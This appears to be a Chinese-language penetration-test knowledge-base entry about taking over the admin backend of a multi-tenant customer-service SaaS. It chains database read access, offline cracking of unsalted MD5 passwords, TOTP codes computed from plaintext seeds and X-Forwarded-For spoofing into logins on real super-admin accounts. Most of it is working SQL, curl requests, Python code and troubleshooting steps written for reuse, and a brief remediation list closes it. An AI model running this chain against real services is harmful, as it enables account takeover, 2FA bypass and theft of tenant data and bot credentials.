# 客服 SaaS 生产库无盐 MD5 口令 + 明文 TOTP 种子 → 超级管理员后台接管

> 适用范围：GoFly / chat-fly 系多租户客服 SaaS。表名前缀 `ans_`，管理 API 为 `apiv2.<domain>/v1/admin/**`（JSON 信封 `{code,msg,data}`，Bearer 会话 + 坐席 IP 白名单）。本条目只讲「凭据面」：库内哈希/2FA 种子 → 后台会话。

## 结论先看
- `ans_agent.password` 是 **32 位无盐 MD5**（不是 bcrypt/argon2/salt+sha256）。实测全表 `length=32 / type=hex32`，**398 席覆盖 8 个租户，只有 220 个不同哈希** → 跨租户大量复用。
- `WHERE password = md5('123456')` → **53/398 席命中**；加 `AND status=1` 收窄到 **15 席启用态、覆盖 7/8 租户**（其中 9 席 `google_key` 非空）。另有 1 席等于 `md5('qwe123')`，其余 22 个常见口令字典 0 命中。4 席 `is_sys=1` 且 `whitelist='*'`。
- `ans_agent.google_key` 是 **2FA TOTP 种子的明文列**：398 席中 **386 席为 32 位 base32 字符集值**，12 席为空。拿到读权限即等于拿到所有人 2FA 的第二因素，可在无受害设备的情况下自算动态码。
- **2FA 不是障碍，已在线实测**：用库内明文种子本地算 TOTP，对 3 个 `is_sys=1` 且 `twoFactorEnabled=true` 的管理员/超级管理员账号各一次登录即 `code:0` 拿到 token；随后 `agent_info` 换发 agentToken、`menus` 返回 93 项菜单 / 42 项 `sys:*`。这是「2FA 完全绕过 + 管理后台控制权」的硬证据。
- 也能命中 `twoFactorEnabled=false` 的超管（google_key 为 NULL 的账号）：`password=123456` 直登即 200 + Bearer，无需任何动态码。
- 同库旁证：`ans_im_bot.token` 存明文 Telegram bot token（getMe 可验活）；第三方应用表存明文 `appId/appSecret`。该库整体是明文凭据面，不止口令列。

## 前置条件
1. **一条只读 SQL 通道连到生产库**。本环境最短路径（两条都已单独入库，可直接复用）：
   - 凭据来源：Nacos `8848` 匿名读命名空间配置（`/nacos/v1/cs/configs?...&tenant=<ns>`），拿到 `postgresql://...user=...&password=<REDACTED>` → 见 kb `nacos-2x-auth-off-namespace-config-export`；
   - 网络通道 A（推荐，零落盘）：APISIX 残留路由 `/zzpg<NN>?q=<base64(SQL)>`，路由 Lua 内写死 PG 凭据（本环境 `ansiox@10.2.23.93:5432`），结果在响应头 `x-pg-0..n` 里分片 base64 → 见 kb `chatfly-zzpg2-residual-route-hardcoded-pg-cred-readonly-sql`；
   - 网络通道 B：坐席票据调 `/v1/admin/agent/set_config` 把 `third_party_app_config.endpoint` 指向内网**无鉴权 etcd**，`PUT /v3/kv/put` 注入 APISIX serverless 路由（自实现 SCRAM-SHA-256 + PG simple query）→ 见 kb `chatfly-apisix-etcd-unauth-route-injection-serverless-command execution validation`。
2. 管理 API 域名可达（`apiv2.<domain>`）；登录接口**无图形码**；2FA 不是障碍（种子就在库里，见 Step 2b / 2c）。
3. 若走公网直连：执行机有系统代理时必须 `curl --noproxy '*'` / `requests trust_env=False`，否则代理挑战页会造出假 200 假 JSON（最常见的假阴性来源）。

## Step 1 判「是不是无盐 MD5 + 复用规模」（一条聚合 SQL，不拉行）
```sql
-- 格式与规模：长度/字符集/总数/去重数一次问完，不导出任何真实口令行
SELECT length(password) AS len, count(*) AS n, count(DISTINCT password) AS distinct
FROM ans_agent
GROUP BY 1;
```
实测回显（/zzpg2 通道 `x-pg` 头解码）：`32 type=hex32 n=398 distinct=220`
判据：
- `len=32` 且全 hex → 无盐 MD5（再用一条已知明文对照确认：本地 `printf 123456 | md5sum` = `e10adc3949ba59abbe56e057f20f883e`，与库内某条逐字相等即定算法）；
- `n >> distinct`（398 vs 220）→ 系统性弱凭据/跨租户复用，不是个例。

```sql
-- 弱凭据计数：只返回计数，不落明文
SELECT count(*) AS total, count(DISTINCT password) AS distinct,
       count(*) FILTER (WHERE password = md5('123456')) AS weak123456
FROM ans_agent;
```
实测回显：`total=398 distinct=220 weak123456=53`
其它字典同理（库内 `LEFT JOIN (VALUES ...) v(pw)` + `md5(v.pw)`，只 `SELECT count(*)`），实测 `qwe123 n=1`，另 22 个常见口令 0。

```sql
-- 定位「启用态 + 可登录 + 无 IP 限制 + 有 2FA 种子」的候选取证集合（只返回少量列，不批量导出）
SELECT email, whitelist, is_sys, (google_key IS NOT NULL) AS has_2fa_seed,
       length(google_key) AS gk_len
FROM ans_agent
WHERE password = md5('123456') AND status = 1;
```
实测回显：15 行，覆盖 7/8 个租户；9 行 `has_2fa_seed=true / gk_len=32`。
判据：`is_sys=1` 是超管，`whitelist='*'` 表示登录时无需伪造 `X-Forwarded-For`，`gk_len=32` 表示该账号 2FA 已开且种子可直接用。

## Step 2 离线还原（本机算，不在线试）
```bash
python3 - <<'PY'
import hashlib
cands = ['123456','12345678','admin','admin123','a123456','111111','qwe123','123123','888888','abc123','123456789','123qwe','Aa123456']
tab = {hashlib.md5(c.encode()).hexdigest(): c for c in cands}
print(tab.get('e10adc3949ba59abbe56e057f20f883e'))   # -> 123456
PY
```
判据：哈希能在本地表里直接命中即口令已知，**不需要任何在线尝试**。

## Step 2b 2FA 种子面：google_key 为明文 base32 TOTP
```sql
-- 种子格式与覆盖度（只返回计数，不导出种子）
SELECT count(*) FILTER (WHERE google_key ~ '^[A-Z2-7]{16,}$') AS b32_vals,
       count(*) AS n,
       count(*) FILTER (WHERE google_key ~ '^[A-Z2-7]{32}$') AS len_vals
FROM ans_agent;
```
实测回显：`google_key n=398 len_vals=32 charset_b32=386 empty=12`
判据：`charset_b32` 占绝大多数且长度 32 → 就是标准 base32 TOTP secret（Google Authenticator 兼容），C 端登录第二因素等于库内明文。

自算动态码（只在本地算，种子不外传）：
```python
import base64, hmac, hashlib, struct, time
def totp(secret, t=None, period=30, digits=6):
    pad = '=' * ((8 - len(secret) % 8) % 8)
    key = base64.b32decode(secret.upper() + pad)
    c = int((t or time.time()) // period)
    h = hmac.new(key, struct.pack('>Q', c), hashlib.sha1).digest()
    o = h[-1] & 0x0f
    return '%0*d' % (digits, (struct.unpack('>I', h[o:o+4])[0] & 0x7fffffff) % 10**digits)
```

## Step 2c 2FA 绕过实测（3/3 个已开 2FA 的 sys1 超管各一次即过）
顺序固定，先证「2FA 确实开着」，再造动态码，否则判据不成立。

```bash
# ① 空 code 打一次：拿到 code:12024 才算「该账号 2FA 已开启」
curl -sS --noproxy '*' -X POST https://apiv2.<domain>/v1/admin/login \
  -H 'Content-Type: application/json' \
  --data '{"username":"<sys1 超管邮箱>","password":"123456","code":""}'
# 实测：{"code":12024,"msg":"请输入Google验证码"}

# ② 从库里取该行的 google_key，本地算 6 位动态码后重打（就是上一步的同一个账号）
curl -sS --noproxy '*' -X POST https://apiv2.<domain>/v1/admin/login \
  -H 'Content-Type: application/json' \
  --data '{"username":"<同一账号>","password":"123456","code":"<TOTP(google_key)>"}'
# 实测：HTTP200 {"code":0,"data":{"token":"<REDACTED>","twoFactorEnabled":true}}
```
实测记录（2026-11-19 16:31–16:40Z，工作机 python 本地生成 TOTP、经记录代理直连 `apiv2.chat-fly.com`）：
- `tes****@gmail.com`（管理员，is_sys=1）：TOTP 由库内 32 位 base32 种子算出 → `code:0` + token，`twoFactorEnabled:true`
- `xiaowu58****@gmail.com`（超管）：同上 → `code:0` + token，`twoFactorEnabled:true`
- `xiaowu3636****@gmail.com`（超管）：同上 → `code:0` + token，`twoFactorEnabled:true`

判据（缺一不成立）：
1. 步骤①的 `code:12024` 证明该账号**真的启用了 2FA**（不是 `twoFactorEnabled=false` 的账号）；
2. 步骤②的 `code:0` + 非空 token 证明**只靠库内种子就过了第二因素**，全程未接触受害者设备/短信/邮箱；
3. `data.twoFactorEnabled` 回显仍为 `true` → 说明不是服务端把 2FA 关掉了，而是我们的码被接受，属真绕过。
边界：**只对该行命中弱口令的账号做一次**，不做批量登录/喷洒；种子与 token 不落外部、不外传。

## Step 3 若目标未开 2FA（google_key 为 NULL）：口令直登
```http
POST /v1/admin/login HTTP/1.1
Host: apiv2.<domain>
Content-Type: application/json

{"username":"<命中弱口令的超管邮箱>","password":"123456","code":""}
```
成功回显（实测）：`{"code":0,"data":{"token":"<REDACTED>","twoFactorEnabled":false}}`

失败信号对照：
- `code!=0` + 「密码错误」 → 口令不对或该账号已改密/停用（回库看 `status`）；
- `code!=0` + 「IP 未在白名单」 → 该坐席 `whitelist` 非 `*`，请求加 `X-Forwarded-For: <whitelist 里的 IP>`（服务端采信 XFF，见 kb `chatfly-apiv2-admin-agent-bfla-frontdesk-to-superadmin-takeover`）；
- `code:12024` + 「请输入Google验证码」 → 2FA 已开，走 Step 2c（不是失败，是必经的探针步）；
- `code!=0` + 「动态码错误」 → TOTP 时间窗漂移，用 `totp(secret, t-30)/(t)/(t+30)` 各试一次；
- 200 但 `data` 为空 → 多半是打到了前置代理/网关的挑战页，检查是否 `--noproxy '*'`。

## Step 4 验证后台权限（判据必须做）
```http
POST /v1/admin/agent/agent_info HTTP/1.1
Host: apiv2.<domain>
Authorization: Bearer <token>
Content-Type: application/json

{}
```
→ 200，返回本人 `email`/`uid`/`id` 并**换发 agentToken**（说明是坐席会话而非仅登录态）。实测：`agentInfo{name=管理员,uid=<REDACTED>,id=<REDACTED>}` + `agentToken: eyJhbGciOiJIUzI1NiJ9...`

```http
POST /v1/admin/agent/menus HTTP/1.1
Host: apiv2.<domain>
Authorization: Bearer <token>
Content-Type: application/json

{}
```
→ 200，`data` 是菜单树。实测：**93 项菜单、42 项 `sys:*` 权限**（角色管理 / 登录安全 / 操作日志 / 证书管理 / 第三方配置）。**这是「后台控制权」的硬判据**：普通坐席只有业务菜单，没有 `sys:*` 组。

```http
POST /v1/admin/agent/agent_list HTTP/1.1
Host: apiv2.<domain>
Authorization: Bearer <token>
Content-Type: application/json

{"pageNo":1,"pageSize":2}
```
→ 200，`data` 里出现坐席列表，含 `role_name=超级管理员`、`whitelist="*"` 的账号。对照组用伪造 token 打同一端点 → `401 {"msg":"path authentication required"}`。

## Step 5（可选旁证）同库其它明文凭据面
```sql
-- Telegram bot token：存明文，可离线验活（只做一次 getMe，不要把 token 打进任何第三方业务请求）
SELECT token FROM ans_im_bot LIMIT 5;
```
```bash
curl -sS --noproxy '*' "https://api.telegram.org/bot<REDACTED>/getMe"
# 活：{"ok":true,"result":{"username":"walletChat1Bot"}}
# 坏：HTTP 401 {"ok":false,"error_code":401,...}
```
同类明文还包括第三方应用 `appId/appSecret`，可作为「该库凭据面整体失守」的补充证据，但不要拿它去登录无关第三方系统。

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| SQL 通道 500/超时 | serverless 路由未生效或 etcd 写入未落盘；PG 账号非 `ansiox` 或 RDS Proxy 安全组不通 |
| 哈希长度 32 但还原不出 | 可能是 MD5(明文+salt) 或 MD5 二次，先取同账号已知口令对照（如自建账号）确认算法 |
| `distinct` 与 `n` 接近（无复用） | 该实例未用弱凭据，改走「重置口令」类路径（kb#39631 的 reset 手法）或转向 2FA 种子面 |
| `WHERE password=md5('123456') AND status=1` 返回 0 行 | 该租户口令面干净：实测某租户 96 个启用账号、94 个开 2FA，957 条弱口令字典对 96 个哈希**零命中** → 别在这一租户上耗，换租户或改走 set_config/Redis 路径 |
| google_key 长度不是 32 / 非 base32 | 可能存的是备用码或加密值；先用 `regexp_matches` 抽样看形态，别直接当 TOTP 用 |
| Step 2c ① 直接返回 `code:0` 而没有 12024 | 该账号 `twoFactorEnabled=false`（google_key 为空），属 Step 3 的直登场景，不算绕过 |
| 登录 200 但拿不到 token | 打到了网关/代理挑战页；或走的是 `/v1/admin/user/login` 之类的错误路由（正确是 `/v1/admin/login`） |
| 登录被白名单拒 | `whitelist` 非 `*`，需补 `X-Forwarded-For` |
| 登录成功但 menus 里没有 `sys:*` | 命中的是普通坐席而非 `is_sys=1`（回库按 `is_sys=1` 重选账号）；或 token 被前置 Envoy 路由拦（可试 `//v1/admin/agent/menus`） |

## 影响
- **管理后台控制权**：命中真实生产超管（非自建账号），可读写全站配置、坐席与租户数据，可下发/改派会话、重置其他坐席口令；实测菜单面 93 项 / 42 项 `sys:*`。
- **2FA 完全绕过（已在线证实）**：3/3 个启用 2FA 的 sys1 管理员用库内明文种子自算动态码一次登录通过，`twoFactorEnabled` 仍为 true；即 2FA 对该体系不提供任何防护。
- **跨租户坐席接管面**：398 席/220 哈希/8 租户，53 席口令可离线还原为 `123456`（启用态 15 席、覆盖 7/8 租户）、1 席为 `qwe123`；加上 386 席明文 TOTP 种子 → 只要具备库读权限，就能逐个租户做后台接管。
- **数据库非预期访问**：public 178 表可读（visitor 级 900 万+、会话级 285 万+ 行；租户表含明文 `secret_key`）。
- **认证体系整体缺陷**：无盐 MD5 + 跨租户/跨品牌同口令复用 + 2FA 种子明文落库 + 旁路明文 bot token / appSecret → 2FA 名存实亡。

## 修复建议
1. 全量重置坐席口令 + 强制强口令策略；哈希改 bcrypt/argon2 并加盐，禁止 MD5。
2. `google_key` 改为服务端 KMS 加密存储、禁止任何接口/备份输出明文；已泄露种子全量重绑，并要求用户重新扫码。
3. 管理端登录强制二次因素（且第二因素不得与口令同库明文存放）+ 设备/IP 约束与超管登录告警。
4. 收敛库凭据（轮换 PostgreSQL 口令、Nacos 开鉴权、RDS Proxy 安全组最小化）；库内 bot token / appSecret 一律加密存储并轮换。
5. 清理 etcd 无鉴权与残留的 `zzpg*` serverless 路由（本次验证路由已在收尾删除）。